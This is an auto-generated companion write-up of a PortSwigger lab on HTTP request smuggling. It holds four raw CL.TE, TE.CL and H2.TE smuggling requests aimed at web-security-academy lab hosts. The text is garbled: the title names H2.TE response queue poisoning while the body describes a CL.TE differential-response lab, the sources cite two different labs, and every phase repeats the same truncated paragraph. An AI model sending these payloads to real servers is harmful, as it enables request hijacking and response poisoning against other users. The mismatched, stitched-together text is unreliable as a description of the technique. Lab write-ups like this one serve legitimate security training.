# Response queue poisoning via H2.TE request smuggling

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D809DC31F01E2E5B`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-11/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-11/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, confirming a CL.TE vulnerability via differential responses! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, confirming a CL.TE vulnerability via differential responses! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for HTTP request smuggling, confirming a CL.TE vulnerability via differential responses and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Burp Suite HTTP history: Let's send that request to Burp Suite's Repeater, and test HTTP request smuggling: Then change the request method to POST: First, we'll test CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) HTTP request smuggling. Send an attack request: Send a normal request: Nope. It doesn't work. Next, we'll test TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header) HTTP request smuggling. Send an attack req

Documented artifact:
POST / HTTP/1.1
Host: 0a38005e0453f16bc058355500550074.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding : chunked

0

GET /404pls HTTP/1.1
X-Foo: x

**Expected:** returns a 404 response: Now, we can confirm that the web application is vulnerable to H2.

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: Let's send that request to Burp Suite's Repeater, and test HTTP request smuggling: Then change the request method to POST: First, we'll test CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) HTTP request smuggling. Send an attack request: Send a normal request: Nope. It doesn't work. Next, we'll test TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header) HTTP request smuggling. Send an attack req

Documented artifact:
POST / HTTP/1.1
Host: 0a38005e0453f16bc058355500550074.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding : chunked

aa

GET /404pls HTTP/1.1
Host: 0acf00f60450a586c32e10f900470091.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

**Expected:** returns a 404 response: Now, we can confirm that the web application is vulnerable to H2.

### exploitation: Exploitation (command 3)

Home page: Burp Suite HTTP history: Let's send that request to Burp Suite's Repeater, and test HTTP request smuggling: Then change the request method to POST: First, we'll test CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) HTTP request smuggling. Send an attack request: Send a normal request: Nope. It doesn't work. Next, we'll test TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header) HTTP request smuggling. Send an attack req

Documented artifact:
POST / HTTP/2
Host: 0a38005e0453f16bc058355500550074.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

smuggled

**Expected:** returns a 404 response: Now, we can confirm that the web application is vulnerable to H2.

### exploitation: Exploitation

Home page: Burp Suite HTTP history: We can send this request to Burp Suite Repeater to test HTTP request smuggling. Then change the request method to POST: Now, we want to confirm the web application is vulnerable to CL.TE HTTP request smuggling (Front-end uses Content-Length header, back-end uses Transfer-Encoding header). To do so, we can first send an attack request: This request will: The front-end server handles the Content-Length header The back-end server handles the Transfer-Encoding hea

Documented artifact:
POST / HTTP/1.1
Host: 0a3b0080037a1918c3ed3938006c0073.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 32
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Foo: x

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-11/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-11/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-4/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
